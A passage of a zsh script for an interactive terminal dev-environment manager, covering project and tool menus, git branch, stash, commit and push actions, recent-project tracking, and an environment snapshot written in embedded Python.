            _cached "subn:$dir" 60 "find ${(q)dir} -name '.git' -type d -mindepth 2 -maxdepth 3 | wc -l | tr -d ' '"
            local sub_repos=$REPLY
            if [ "$sub_repos" -gt 0 ]; then
                # It's both a repo AND a category (like clients/)
                local total=$((sub_repos + 1))
                cdirs+=("$dir")
                clabels+=("${name}/")
                _tok_badge "$dir"
                chints+=("${CYAN}${total}${NC} repos  ${DIM}(incl. root)${NC}$REPLY")
            else
                # Regular repo at root level
                other_count=$((other_count + 1))
            fi
        fi
    done

    # Add "Other" category for root-level repos
    if [ "$other_count" -gt 0 ]; then
        cdirs+=("__other__")
        clabels+=("other")
        chints+=("${CYAN}${other_count}${NC} repos")
    fi

    _cached mm_proj 60 "find ${(q)DEV_PROJECTS} -name '.git' -type d -maxdepth 3 | wc -l | tr -d ' '"
    local total_repos=$REPLY

    local joined_l=$(_mjoin "${clabels[@]}")
    local joined_h=$(_mjoin "${chints[@]}")

    menu "📂 Projects  ${DIM}(${total_repos} repos)${NC}" "$joined_l" "$joined_h"

    if [ "$SELECTED" != "q" ] && [ -n "$SELECTED" ]; then
        local sel_dir="${cdirs[$SELECTED]}"
        local sel_name="${clabels[$SELECTED]}"

        if [ "$sel_dir" = "__recent__" ]; then
            menu_project_recent
        elif [ "$sel_dir" = "__other__" ]; then
            menu_project_category "other" "__other__"
        else
            menu_project_category "$sel_name" "$sel_dir"
        fi
    else
        menu_main
    fi
}

menu_project_recent() {
    _menu_loading "⏱ Recent"
    _tok_load
    local -a plabels=() phints=() pdirs=()

    while IFS= read -r dir; do
        [ -z "$dir" ] && continue
        [ ! -d "$dir" ] && continue
        local name=$(basename "$dir")
        pdirs+=("$dir")
        plabels+=("$name")
        _cached "hint:$dir" 30 "repo_hint ${(q)dir}"
        local _h=$REPLY; _tok_badge "$dir"
        phints+=("$_h$REPLY")
    done < "$DEV_RECENT"

    if [ ${#plabels[@]} -eq 0 ]; then
        menu_projects
        return
    fi

    local joined_l=$(_mjoin "${plabels[@]}")
    local joined_h=$(_mjoin "${phints[@]}")

    menu "⏱ Recent  ${DIM}(${#plabels[@]} projects)${NC}" "$joined_l" "$joined_h"

    if [ "$SELECTED" != "q" ] && [ -n "$SELECTED" ]; then
        local sel_name="${plabels[$SELECTED]}"
        sel_name=$(echo "$sel_name" | sed 's/\x1b\[[0-9;]*m//g' | awk '{print $1}')
        _PROJ_BACK="recent"
        menu_project_action "$sel_name" "${pdirs[$SELECTED]}"
    else
        menu_projects
    fi
}

menu_project_category() {
    local cat_name="$1" cat_dir="$2"
    _menu_loading "📂 ${cat_name}"
    _tok_load

    local -a plabels=() phints=() pdirs=()

    if [ "$cat_dir" = "__other__" ]; then
        # Root-level repos only (dirs with .git but no sub-repos)
        for dir in $DEV_PROJECTS/*/; do
            [ ! -d "$dir/.git" ] && continue
            _cached "subn:$dir" 60 "find ${(q)dir} -name '.git' -type d -mindepth 2 -maxdepth 3 | wc -l | tr -d ' '"
            local sub_repos=$REPLY
            [ "$sub_repos" -gt 0 ] && continue
            local name=$(basename "$dir")
            pdirs+=("$dir")
            plabels+=("$name")
            _cached "hint:$dir" 30 "repo_hint ${(q)dir}"
            local _h=$REPLY; _tok_badge "$dir"
            phints+=("$_h$REPLY")
        done
    else
        # If the category dir itself is a repo, include it
        if [ -d "$cat_dir/.git" ]; then
            pdirs+=("$cat_dir")
            plabels+=("$(basename $cat_dir)  ${DIM}(root)${NC}")
            _cached "hint:$cat_dir" 30 "repo_hint ${(q)cat_dir}"
            local _h=$REPLY; _tok_badge "$cat_dir"
            phints+=("$_h$REPLY")
        fi

        # Find repos inside this category (1-2 levels deep)
        _cached "catls:$cat_dir" 60 "find ${(q)cat_dir} -name '.git' -type d -mindepth 2 -maxdepth 3"
        local _cat_gitdirs="$REPLY"
        while IFS= read -r gitdir; do
            [ -z "$gitdir" ] && continue
            local dir=$(dirname "$gitdir")
            [ "$dir" = "${cat_dir%/}" ] && continue  # skip root, already added
            local rel=${dir#${cat_dir}}
            pdirs+=("$dir")
            plabels+=("$rel")
            _cached "hint:$dir" 30 "repo_hint ${(q)dir}"
            local _h=$REPLY; _tok_badge "$dir"
            phints+=("$_h$REPLY")
        done <<< "$_cat_gitdirs"
    fi

    if [ ${#plabels[@]} -eq 0 ]; then
        menu "📂 ${cat_name}  ${DIM}(empty)${NC}" "No repos found" "${YELLOW}Add git repos to this folder${NC}"
        menu_projects
        return
    fi

    local joined_l=$(_mjoin "${plabels[@]}")
    local joined_h=$(_mjoin "${phints[@]}")

    menu "📂 ${cat_name}  ${DIM}(${#plabels[@]} repos)${NC}" "$joined_l" "$joined_h"

    if [ "$SELECTED" != "q" ] && [ -n "$SELECTED" ]; then
        local sel_name="${plabels[$SELECTED]}"
        # Strip any dim text from name for display
        sel_name=$(echo "$sel_name" | sed 's/\x1b\[[0-9;]*m//g' | awk '{print $1}')
        _PROJ_BACK="cat" _PROJ_BACK_NAME="$cat_name" _PROJ_BACK_DIR="$cat_dir"
        menu_project_action "$sel_name" "${pdirs[$SELECTED]}"
    else
        menu_projects
    fi
}

# ───────────────────────────────────────────────
#  Recent projects tracker
# ───────────────────────────────────────────────
_track_recent() {
    local dir="$1"
    local file="$DEV_RECENT"
    # Move dir to the top, keep 5. Use a fixed-string, whole-line match
    # (grep -Fxv) so a path containing regex metacharacters like '[' can't
    # error out and wipe the list; write via a unique temp + atomic rename so
    # concurrent dev instances (TUI + an MCP call) can't clobber each other.
    if [ -f "$file" ]; then
        local tf
        tf=$(mktemp "${file}.XXXXXX" 2>/dev/null) || return 0
        { echo "$dir"; grep -Fxv -- "$dir" "$file" 2>/dev/null | head -4; } > "$tf"
        mv -f "$tf" "$file" 2>/dev/null || rm -f "$tf" 2>/dev/null
    else
        echo "$dir" > "$file"
    fi
}

# ───────────────────────────────────────────────
#  Branch switching
# ───────────────────────────────────────────────
menu_project_branches() {
    local name="$1" dir="$2"
    local current=$(git -C "$dir" branch --show-current 2>/dev/null)

    local -a blabels=() bhints=()
    blabels+=("New Branch")
    bhints+=("${DIM}Create and switch to a new branch${NC}")

    while IFS= read -r b; do
        b=$(echo "$b" | sed 's/^[ *]*//')
        [ -z "$b" ] && continue
        if [ "$b" = "$current" ]; then
            blabels+=("$b")
            bhints+=("${GREEN}● current${NC}")
        else
            blabels+=("$b")
            bhints+=("${DIM}switch to this branch${NC}")
        fi
    done < <(git -C "$dir" branch 2>/dev/null)

    local joined_l=$(_mjoin "${blabels[@]}")
    local joined_h=$(_mjoin "${bhints[@]}")

    menu "🌿 Branches  ${DIM}${name}${NC}" "$joined_l" "$joined_h"

    if [ "$SELECTED" = "q" ]; then
        menu_project_action "$name" "$dir"
        return
    fi

    if [ "$SELECTED" = "1" ]; then
        clear; echo ""
        echo -n "  ${BOLD}New branch name: ${NC}"
        printf "\033[?25h"
        read -r newbranch
        printf "\033[?25l"
        if [ -n "$newbranch" ]; then
            git -C "$dir" checkout -b "$newbranch" 2>&1 | sed 's/^/  /'
            _cache_clear "hint:$dir"
        else
            echo "  ${RED}Cancelled${NC}"
        fi
        echo ""; echo "  ${DIM}Press any key...${NC}"; read -rsk1
        menu_project_action "$name" "$dir"
        return
    fi

    local sel_branch="${blabels[$SELECTED]}"
    if [ "$sel_branch" = "$current" ]; then
        menu_project_branches "$name" "$dir"
        return
    fi

    clear; echo ""
    echo "  ${YELLOW}Switching to ${sel_branch}...${NC}"
    git -C "$dir" checkout "$sel_branch" 2>&1 | sed 's/^/  /'
    _cache_clear "hint:$dir"
    echo ""; echo "  ${DIM}Press any key...${NC}"; read -rsk1
    menu_project_action "$name" "$dir"
}

# ───────────────────────────────────────────────
#  Git stash
# ───────────────────────────────────────────────
menu_project_stash() {
    local name="$1" dir="$2"
    local stash_count=$(git -C "$dir" stash list 2>/dev/null | wc -l | tr -d ' ')

    local labels="Stash Save|Stash Pop|Stash List"
    local hints=""
    hints+="${GREEN}Save current changes to stash${NC}|"
    [ "$stash_count" -gt 0 ] && hints+="${CYAN}Apply & remove latest stash${NC}|" || hints+="${DIM}No stashes to pop${NC}|"
    hints+="${DIM}${stash_count} stashes${NC}"

    menu "📋 Stash  ${DIM}${name}${NC}" "$labels" "$hints"

    case $SELECTED in
        1) # Save
            clear; echo ""
            echo -n "  ${BOLD}Stash message (optional): ${NC}"
            printf "\033[?25h"
            read -r stash_msg
            printf "\033[?25l"
            if [ -n "$stash_msg" ]; then
                git -C "$dir" stash push -m "$stash_msg" 2>&1 | sed 's/^/  /'
            else
                git -C "$dir" stash push 2>&1 | sed 's/^/  /'
            fi
            _cache_clear "hint:$dir"
            echo ""; echo "  ${DIM}Press any key...${NC}"; read -rsk1
            menu_project_action "$name" "$dir"
            ;;
        2) # Pop
            clear; echo ""
            if [ "$stash_count" -eq 0 ]; then
                echo "  ${RED}No stashes to pop${NC}"
            else
                echo "  ${YELLOW}Popping latest stash...${NC}"
                git -C "$dir" stash pop 2>&1 | sed 's/^/  /'
                _cache_clear "hint:$dir"
            fi
            echo ""; echo "  ${DIM}Press any key...${NC}"; read -rsk1
            menu_project_action "$name" "$dir"
            ;;
        3) # List
            clear; echo ""
            echo "  ${BOLD}${CYAN}Stash List${NC}"
            echo "  ${DIM}─────────────────────────────────────${NC}"
            if [ "$stash_count" -eq 0 ]; then
                echo "  ${DIM}No stashes${NC}"
            else
                git -C "$dir" stash list 2>/dev/null | sed 's/^/  /'
            fi
            echo ""; echo "  ${DIM}Press any key...${NC}"; read -rsk1
            menu_project_stash "$name" "$dir"
            ;;
        q) menu_project_action "$name" "$dir" ;;
    esac
}

menu_project_action() {
    local name="$1" dir="$2"
    _menu_loading "📦 ${name}"
    local branch=$(git -C "$dir" branch --show-current 2>/dev/null)
    local staged=$(git -C "$dir" diff --cached --numstat 2>/dev/null | wc -l | tr -d ' ')
    local unstaged=$(git -C "$dir" diff --numstat 2>/dev/null | wc -l | tr -d ' ')
    local untracked=$(git -C "$dir" ls-files --others --exclude-standard 2>/dev/null | wc -l | tr -d ' ')
    local ahead=$(git -C "$dir" rev-list --count @{u}..HEAD 2>/dev/null || echo "0")

    # Check for custom run command (.devrun file)
    local run_hint="${DIM}No known entry point${NC}"
    local run_cmd=""
    if [ -f "$dir/.devrun" ]; then
        run_cmd=$(cat "$dir/.devrun" | head -1)
        run_hint="${GREEN}${run_cmd}${NC}  ${DIM}(.devrun)${NC}"
    elif [ -f "$dir/package.json" ]; then
        local has_dev=$(grep -q '"dev"' "$dir/package.json" 2>/dev/null && echo "yes")
        local has_start=$(grep -q '"start"' "$dir/package.json" 2>/dev/null && echo "yes")
        if [ "$has_dev" = "yes" ]; then
            run_hint="${GREEN}npm run dev${NC}"
            run_cmd="npm run dev"
        elif [ "$has_start" = "yes" ]; then
            run_hint="${GREEN}npm start${NC}"
            run_cmd="npm start"
        fi
    elif [ -f "$dir/main.py" ]; then
        run_hint="${GREEN}python main.py${NC}"
        run_cmd="python3 main.py"
    elif [ -f "$dir/app.py" ]; then
        run_hint="${GREEN}python app.py${NC}"
        run_cmd="python3 app.py"
    elif [ -f "$dir/manage.py" ]; then
        run_hint="${GREEN}python manage.py runserver${NC}"
        run_cmd="python3 manage.py runserver"
    elif [ -f "$dir/index.html" ]; then
        run_hint="${GREEN}open index.html${NC}"
        run_cmd="open index.html"
    elif [ -f "$dir/Makefile" ]; then
        run_hint="${GREEN}make${NC}"
        run_cmd="make"
    fi

    # Check for README
    local readme=""
    for f in README.md readme.md README README.txt; do
        [ -f "$dir/$f" ] && readme="$dir/$f" && break
    done
    local readme_hint=""
    [ -n "$readme" ] && readme_hint="${GREEN}$(basename $readme)${NC}" || readme_hint="${DIM}No README${NC}"

    # Branch & stash counts
    local branch_count=$(git -C "$dir" branch 2>/dev/null | wc -l | tr -d ' ')
    local stash_count=$(git -C "$dir" stash list 2>/dev/null | wc -l | tr -d ' ')

    local labels="Run|Set Run Cmd|README|Status|Branches|Stash|Stage All|Commit|Upload|Update|Open"
    local hints=""
    hints+="${run_hint}|"
    hints+="Set custom run command  ${DIM}(.devrun)${NC}|"
    hints+="${readme_hint}|"
    hints+="View changes, log, branch|"
    hints+="${CYAN}${branch_count}${NC} branches  ${DIM}switch / create${NC}|"
    [ "$stash_count" -gt 0 ] && hints+="${CYAN}${stash_count}${NC} stashed  ${DIM}save / pop / list${NC}|" || hints+="${DIM}stash / pop / list${NC}|"
    [ "$((unstaged + untracked))" -gt 0 ] && hints+="${GREEN}git add .${NC}  (${unstaged} modified, ${untracked} untracked)|" || hints+="${DIM}Nothing to stage${NC}|"
    [ "$staged" -gt 0 ] && hints+="${GREEN}git commit${NC}  (${staged} files staged)|" || hints+="${DIM}Nothing staged${NC}|"
    [ "$ahead" -gt 0 ] 2>/dev/null && hints+="${CYAN}git push${NC}  (${ahead} commits to push)|" || hints+="${CYAN}git push${NC}|"
    hints+="${CYAN}git pull${NC}  (fetch latest)|"
    hints+="${CYAN}cd${NC} into project"

    # Track recent project (once per visit — this menu re-renders after
    # every sub-action and shouldn't rewrite the file each time)
    if [ "$_TRACKED_RECENT" != "$dir" ]; then
        _track_recent "$dir"
        _TRACKED_RECENT="$dir"
    fi

    menu "📦 ${name}  ${DIM}${branch}${NC}" "$labels" "$hints"

    case $SELECTED in
        1) # Run
            if [ -z "$run_cmd" ]; then
                clear; echo ""
                echo "  ${RED}No entry point found${NC}"
                echo "  ${DIM}Set one with 'Set Run Cmd' or add a .devrun file${NC}"
                echo ""; echo "  ${DIM}Press any key...${NC}"; read -rsk1
                menu_project_action "$name" "$dir"
            else
                if ! _validate_run_cmd "$run_cmd"; then
                    echo "  ${DIM}Press any key...${NC}"; read -rsk1
                    menu_project_action "$name" "$dir"
                    return
                fi
                clear; printf "\033[?25h"
                echo ""
                echo "  ${GREEN}Running ${name}...${NC}"
                echo "  ${DIM}${run_cmd}${NC}"
                echo ""
                cd "$dir" && eval "$run_cmd"
            fi
            ;;
        2) # Set Run Cmd
            clear; echo ""
            echo "  ${BOLD}Set run command for ${name}${NC}"
            echo "  ${DIM}This saves to ${dir}/.devrun${NC}"
            echo ""
            if [ -f "$dir/.devrun" ]; then
                echo "  Current: ${CYAN}$(cat "$dir/.devrun" | head -1)${NC}"
                echo ""
            fi
            echo -n "  ${BOLD}Command: ${NC}"
            printf "\033[?25h"
            read -r cmd
            printf "\033[?25l"
            if [ -n "$cmd" ]; then
                echo "$cmd" > "$dir/.devrun"
                echo "  ${GREEN}Saved!${NC}"
            else
                echo "  ${RED}Cancelled${NC}"
            fi
            echo ""; echo "  ${DIM}Press any key...${NC}"; read -rsk1
            menu_project_action "$name" "$dir"
            ;;
        3) # README
            clear
            if [ -n "$readme" ]; then
                # No glow (optional): the plain fallback has no pager, so wait for a
                # key — otherwise the menu repaint below wipes it instantly.
                glow -p "$readme" 2>/dev/null || { cat "$readme" | head -60 | sed 's/^/  /'; echo ""; echo "  ${DIM}Press any key...${NC}"; read -rsk1; }
            else
                echo ""
                echo "  ${RED}No README found in ${name}${NC}"
                echo ""; echo "  ${DIM}Press any key...${NC}"; read -rsk1
            fi
            menu_project_action "$name" "$dir"
            ;;
        4) # Status
            clear; echo ""
            echo "  ${BOLD}${name}${NC}  ${CYAN}${branch}${NC}"
            echo "  ${DIM}─────────────────────────────────────${NC}"
            echo "  Path:      ${DIM}${dir}${NC}"
            echo "  Staged:    ${GREEN}${staged} files${NC}"
            echo "  Modified:  ${YELLOW}${unstaged} files${NC}"
            echo "  Untracked: ${RED}${untracked} files${NC}"
            [ "$ahead" -gt 0 ] 2>/dev/null && echo "  To push:   ${BLUE}${ahead} commits${NC}"
            [ -n "$run_cmd" ] && echo "  Run cmd:   ${CYAN}${run_cmd}${NC}"
            echo ""
            echo "  ${BOLD}Recent commits${NC}"
            git -C "$dir" log --oneline -5 2>/dev/null | sed 's/^/  /'
            echo ""
            echo "  ${BOLD}Changed files${NC}"
            git -C "$dir" status --short 2>/dev/null | head -10 | sed 's/^/  /'
            echo ""; echo "  ${DIM}Press any key...${NC}"; read -rsk1
            menu_project_action "$name" "$dir"
            ;;
        5) # Branches
            menu_project_branches "$name" "$dir"
            ;;
        6) # Stash
            menu_project_stash "$name" "$dir"
            ;;
        7) # Stage All
            clear; echo ""
            echo "  ${YELLOW}Staging all changes in ${name}...${NC}"
            git -C "$dir" add -A 2>&1 | sed 's/^/  /'
            _cache_clear "hint:$dir"
            echo "  ${GREEN}Done${NC}"
            git -C "$dir" status --short 2>/dev/null | head -10 | sed 's/^/  /'
            echo ""; echo "  ${DIM}Press any key...${NC}"; read -rsk1
            menu_project_action "$name" "$dir"
            ;;
        8) # Commit
            clear; echo ""
            if [ "$staged" -eq 0 ]; then
                echo "  ${RED}Nothing staged to commit${NC}"
                echo "  ${DIM}Stage files first${NC}"
            else
                echo -n "  ${BOLD}Commit message: ${NC}"
                printf "\033[?25h"
                read -r msg
                printf "\033[?25l"
                if [ -n "$msg" ]; then
                    git -C "$dir" commit -m "$msg" 2>&1 | sed 's/^/  /'
                    _cache_clear "hint:$dir"
                else
                    echo "  ${RED}Cancelled (empty message)${NC}"
                fi
            fi
            echo ""; echo "  ${DIM}Press any key...${NC}"; read -rsk1
            menu_project_action "$name" "$dir"
            ;;
        9) # Upload (push)
            clear; echo ""
            echo "  ${YELLOW}Pushing ${name}...${NC}"
            git -C "$dir" push 2>&1 | sed 's/^/  /'
            _cache_clear "hint:$dir"
            echo ""; echo "  ${DIM}Press any key...${NC}"; read -rsk1
            menu_project_action "$name" "$dir"
            ;;
        10) # Update (pull)
            clear; echo ""
            echo "  ${YELLOW}Pulling ${name}...${NC}"
            git -C "$dir" pull 2>&1 | sed 's/^/  /'
            _cache_clear "hint:$dir"
            echo ""; echo "  ${DIM}Press any key...${NC}"; read -rsk1
            menu_project_action "$name" "$dir"
            ;;
        11) # Open
            clear; printf "\033[?25h"
            echo "  ${GREEN}Opening ${name}${NC}"
            echo "  ${DIM}cd ${dir}${NC}"
            cd "$dir"
            exec $SHELL
            ;;
        q) # Back to wherever this project was opened from
            case "$_PROJ_BACK" in
                recent) menu_project_recent ;;
                cat)    menu_project_category "$_PROJ_BACK_NAME" "$_PROJ_BACK_DIR" ;;
                *)      menu_projects ;;
            esac
            ;;
    esac
}

# ───────────────────────────────────────────────
#  Menu: Tools
# ───────────────────────────────────────────────
menu_tools() {
    _menu_loading "🔧 Tools"
    local -a tlabels=() thints=() tdirs=()

    # Find all dirs with .git inside $DEV_TOOLS (actual projects)
    _cached tools_ls 60 "find ${(q)DEV_TOOLS} -name '.git' -type d -maxdepth 4"
    local _tool_gitdirs="$REPLY"
    while IFS= read -r gitdir; do
        [ -z "$gitdir" ] && continue
        local dir=$(dirname "$gitdir")
        # Strip the actual scanned root ($DEV_TOOLS), not a hardcoded ~/tools,
        # so a configured tools_dir still yields short relative labels.
        local rel=${dir#${DEV_TOOLS%/}/}
        tdirs+=("$dir")
        tlabels+=("$rel")
        _cached "toolbr:$dir" 60 "git -C ${(q)dir} branch --show-current"
        thints+=("${CYAN}${REPLY}${NC}  ${DIM}git${NC}")
    done <<< "$_tool_gitdirs"

    if [ ${#tlabels[@]} -eq 0 ]; then
        menu "🔧 Tools" "No tools found" "${YELLOW}Add git repos to $DEV_TOOLS/${NC}"
        menu_main
        return
    fi

    local joined_l=$(_mjoin "${tlabels[@]}")
    local joined_h=$(_mjoin "${thints[@]}")

    menu "🔧 Tools" "$joined_l" "$joined_h"

    if [ "$SELECTED" != "q" ] && [ -n "$SELECTED" ]; then
        menu_tool_action "${tlabels[$SELECTED]}" "${tdirs[$SELECTED]}"
    else
        menu_main
    fi
}

menu_tool_action() {
    local name="$1" dir="$2"

    local labels="Start|Stop|Update|Open"
    local hints="${GREEN}Run the tool${NC}|${RED}Stop the tool${NC}|${CYAN}git pull${NC}  (fetch latest)|${CYAN}cd${NC} into folder"

    menu "🔧 ${name}" "$labels" "$hints"

    case $SELECTED in
        1)
            clear; echo ""
            echo "  ${YELLOW}Starting ${name}...${NC}"
            # Check for common entry points
            if [ -f "$dir/package.json" ]; then
                echo "  ${DIM}npm start${NC}"
                (cd "$dir" && npm start 2>&1) | sed 's/^/  /'
            elif [ -f "$dir/main.py" ]; then
                echo "  ${DIM}python main.py${NC}"
                (cd "$dir" && python3 main.py 2>&1) | sed 's/^/  /'
            elif [ -f "$dir/Makefile" ]; then
                echo "  ${DIM}make${NC}"
                (cd "$dir" && make 2>&1) | sed 's/^/  /'
            else
                echo "  ${RED}No known entry point (package.json / main.py / Makefile)${NC}"
            fi
            echo ""; echo "  ${DIM}Press any key...${NC}"; read -rsk1
            menu_tool_action "$name" "$dir"
            ;;
        2)
            clear; echo ""; printf "\033[?25h"
            echo "  ${YELLOW}Stopping ${name}...${NC}"
            # pkill -f matches the WHOLE command line of every process, so a bare
            # `pkill -f "$dir"` would also kill an editor/terminal that merely has
            # the path in its argv. Show exactly what matches and confirm first.
            local -a cand_pids=(${(f)"$(pgrep -f -- "$dir" 2>/dev/null)"})
            # Never include our own shell/pgrep in the candidates
            cand_pids=(${cand_pids:#$$})
            if [ ${#cand_pids[@]} -eq 0 ]; then
                echo "  ${YELLOW}No running process found for this path${NC}"
            else
                echo "  ${DIM}Matching processes:${NC}"
                local _p
                for _p in $cand_pids; do
                    echo "    ${DIM}PID ${_p}:${NC} $(ps -p $_p -o command= 2>/dev/null | cut -c1-70)"
                done
                printf "  ${RED}Kill these %d process(es)?${NC} [y/N] " ${#cand_pids[@]}
                local ans; read -rk1 ans; echo ""
                if [[ "$ans" == [yY] ]]; then
                    kill $cand_pids 2>/dev/null
                    echo "  ${GREEN}Stopped${NC}"
                else
                    echo "  ${DIM}Cancelled${NC}"
                fi
            fi
            echo ""; echo "  ${DIM}Press any key...${NC}"; read -rsk1
            menu_tool_action "$name" "$dir"
            ;;
        3)
            clear; echo ""
            echo "  ${YELLOW}Updating ${name}...${NC}"
            git -C "$dir" pull 2>&1 | sed 's/^/  /'
            echo ""; echo "  ${DIM}Press any key...${NC}"; read -rsk1
            menu_tool_action "$name" "$dir"
            ;;
        4)
            clear; printf "\033[?25h"
            echo "  ${GREEN}Opening ${name}${NC}"
            cd "$dir"
            exec $SHELL
            ;;
        q) menu_tools ;;
    esac
}

# ───────────────────────────────────────────────
#  Info — JSON snapshot (CLI/MCP) or pretty panel (TUI)
# ───────────────────────────────────────────────
show_info() {
    # CLI / MCP (no "tui" arg): emit a machine-readable JSON snapshot — this is
    # the documented contract (`dev help` and CLAUDE.md both call `dev info` a
    # JSON snapshot, and the MCP dev_info tool consumes it). The TUI menu passes
    # "tui" and gets the pretty, paginated panel below instead.
    if [ "$1" != "tui" ]; then
        python3 - "$DEV_SELF" <<'PYEOF'
import json, subprocess, re, sys, shlex

DEV = shlex.quote(sys.argv[1])   # this script's own path — `dev` may not be on PATH

def run(cmd, t=25):
    try:
        return subprocess.check_output(cmd, shell=True, text=True, stderr=subprocess.DEVNULL, timeout=t).strip()
    except Exception:
        return ""

info = {}

# Services — parse `dev status`, stripping ANSI
svcs = {}
for line in run(f"{DEV} status").split("\n"):
    line = re.sub(r'\x1b\[[0-9;]*m', '', line).strip()
    parts = line.split()
    if len(parts) >= 2 and parts[-1] in ("on", "off"):
        svcs[parts[0]] = parts[-1]
info["services"] = svcs

info["versions"] = {
    "node": run("node --version"),
    "python": run("python3 --version"),
    "npm": run("npm --version"),
}
info["pyenv_versions"] = [v for v in run("pyenv versions --bare").split("\n") if v]

pip = run("pip3 list --format=json")
try:
    info["pip_packages"] = json.loads(pip) if pip else []
except Exception:
    info["pip_packages"] = []

npm = run("npm list -g --depth=0 --json")
try:
    deps = json.loads(npm).get("dependencies", {}) if npm else {}
    info["npm_global"] = [{"name": k, "version": v.get("version", "")} for k, v in deps.items()]
except Exception:
    info["npm_global"] = []

# Read models from on-disk manifests so they appear even when the server is down.
# Honor $OLLAMA_MODELS, and keep the registry host for non-default registries so
# the reported name is one `ollama run`/`ollama rm` will actually accept.
import os as _os
ol_models = []
ol_root = _os.environ.get("OLLAMA_MODELS", _os.path.expanduser("~/.ollama/models"))
ol_base = _os.path.join(ol_root, "manifests")
for r, _d, fs in _os.walk(ol_base):
    for f in fs:
        parts = _os.path.relpath(_os.path.join(r, f), ol_base).split(_os.sep)
        # manifests/<registry>/<namespace>/<model>/<tag>
        if len(parts) >= 4:
            registry, ns, model, tag = parts[0], parts[-3], parts[-2], parts[-1]
            if registry == "registry.ollama.ai":
                name = f"{model}:{tag}" if ns == "library" else f"{ns}/{model}:{tag}"
            else:
                name = f"{registry}/{ns}/{model}:{tag}"
            ol_models.append(name)
info["ollama_models"] = sorted(set(ol_models))

info["docker_containers"] = []
for l in run("docker ps -a --format '{{.Names}}|{{.Status}}'").split("\n"):
    if not l:
        continue
    parts = l.split("|", 1)
    if len(parts) == 2:
        info["docker_containers"].append({"name": parts[0], "status": parts[1]})

ports, seen = [], set()
for line in run("lsof -iTCP -sTCP:LISTEN -nP 2>/dev/null").split("\n")[1:]:
    parts = line.split()
    if len(parts) < 9:
        continue
    # Parse from the end — the COMMAND column can contain spaces (e.g.
    # "Code Helper"), which shifts a fixed index and drops the port entirely.
    addr = parts[-2] if parts[-1] == "(LISTEN)" else parts[-1]
    m = re.search(r':(\d+)$', addr)
    if not m:
        continue
    key = (parts[1], m.group(1))
    if key in seen:
        continue
    seen.add(key)
    ports.append({"proc": parts[0], "pid": int(parts[1]), "port": int(m.group(1))})
info["ports"] = ports

print(json.dumps(info, indent=2))
PYEOF
        return
    fi

    clear
    echo ""
    echo "  ${BOLD}${CYAN}Dev Environment Snapshot${NC}"
    echo "  ${DIM}─────────────────────────────────────${NC}"
    echo ""

    local py_bin="${PYENV_ROOT:-$HOME/.pyenv}/shims/python3"
    [ ! -x "$py_bin" ] && py_bin="python3"
    local pip_bin="${PYENV_ROOT:-$HOME/.pyenv}/shims/pip"
    [ ! -x "$pip_bin" ] && pip_bin="pip"

    echo "  ${BOLD}Services${NC}"
    for i in {1..${#SVC_NAMES[@]}}; do
        local s="${SVC_NAMES[$i]}"
        printf "    %-12s %b\n" "$s" "$(dot $(svc_status $s)) $(svc_status $s)"
    done

    echo ""
    echo "  ${BOLD}Node${NC}: $(node -v 2>/dev/null)"
    echo "  ${BOLD}Python${NC}: $($py_bin --version 2>/dev/null)"
    echo ""
    echo "  ${BOLD}npm global${NC}"
    npm list -g --depth=0 2>/dev/null | tail -n +2 | sed 's/^/    /'
    echo ""
    echo "  ${BOLD}pip packages${NC}"
    $pip_bin list 2>/dev/null | sed 's/^/    /'
    echo ""

    echo "  ${DIM}Press any key...${NC}"
    read -rsk1
}

# ───────────────────────────────────────────────
#  Menu: CLI status (non-interactive)
# ───────────────────────────────────────────────
cli_status() {
    # Force = live data, but probed in parallel (also speeds up dev context)
    _svc_refresh force
    echo ""
    echo "  ${BOLD}${CYAN}Dev Services${NC}"
    echo "  ${BOLD}─────────────────────${NC}"
    for i in {1..${#SVC_NAMES[@]}}; do
        local name="${SVC_NAMES[$i]}"
        local st="${_SVC_STATE[$name]:-off}"
        printf "  %-14s %b\n" "$name" "$(dot $st) ${st}"
    done
    echo ""
    echo "  ${DIM}Start a service:  dev start <name>${NC}"
    echo "  ${DIM}Full menu:        dev${NC}"
    echo ""
}

cli_help() {
    echo ""
    echo "  ${BOLD}${CYAN}⚡ dev${NC} — Dev Environment Manager"
    echo "  ${DIM}─────────────────────────────────────────────────────${NC}"
    echo ""
    echo "  ${BOLD}Interactive mode${NC} ${DIM}(recommended)${NC}"
    echo "  ${GREEN}dev${NC}                         Full TUI with arrow-key navigation"
    echo "                              ${DIM}↑↓ navigate  → select  ← q back${NC}"
    echo ""
    echo "  ${BOLD}Services${NC}  ${DIM}$(_svc_list)${NC}"
    echo "  ${GREEN}dev start <name>${NC}            Start a service"
    echo "  ${GREEN}dev stop <name>${NC}             Stop a service"
    echo "  ${GREEN}dev restart <name>${NC}          Restart a service"
    echo "  ${GREEN}dev toggle <name>${NC}           Start if stopped, stop if running"
    echo "  ${GREEN}dev status${NC}                  Show what's running"
    echo "  ${GREEN}dev logs <svc> [-f]${NC}         View service logs (-f to follow)"
    echo ""
    echo "  ${BOLD}Projects${NC}"
    echo "  ${GREEN}dev open <name>${NC}             Open project in shell"
    echo "  ${GREEN}dev run <name>${NC}              Run project's entry point"
    echo "  ${GREEN}dev update-all${NC}              Git pull all repos"
    echo "  ${GREEN}dev init <tmpl> <name>${NC}      Scaffold new project (next/fastapi/express/flutter/python)"
    echo ""
    echo "  ${BOLD}System & Monitoring${NC}"
    echo "  ${GREEN}dev system${NC}                  System info (CPU, RAM, disk)"
    echo "  ${GREEN}dev system live${NC}             Live system monitor (refreshes every 2s)"
    echo "  ${GREEN}dev top${NC}                     Live process monitor (mini htop)"
    echo "  ${GREEN}dev disk${NC}                    Disk usage dashboard"
    echo "  ${GREEN}dev tokens [today|7d]${NC}       Claude Code tokens per folder (tree)"
    echo "  ${GREEN}dev tokens list${NC}             Flat per-project table"
    echo "  ${GREEN}dev tokens sessions|now|limits${NC}  Per session · live · limit hits"
    echo "  ${GREEN}dev ip${NC}                      Network info (local/public IP, WiFi, Tailscale)"
    echo "  ${GREEN}dev docker stats${NC}            Container CPU/memory usage"
    echo ""
    echo "  ${BOLD}Port Management${NC}"
    echo "  ${GREEN}dev port${NC}                    Smart port map (which project owns each port)"
    echo "  ${GREEN}dev port check <port>${NC}       Check if port is free, who's using it"
    echo "  ${GREEN}dev port free [base]${NC}        Find next available port from base (default 3000)"
    echo "  ${GREEN}dev port register <n> <p>${NC}   Register a project name to a port"
    echo "  ${GREEN}dev port unregister <n>${NC}     Remove a port registration"
    echo ""
    echo "  ${BOLD}Lookup${NC}"
    echo "  ${GREEN}dev search <query>${NC}          Search installed tools/packages"
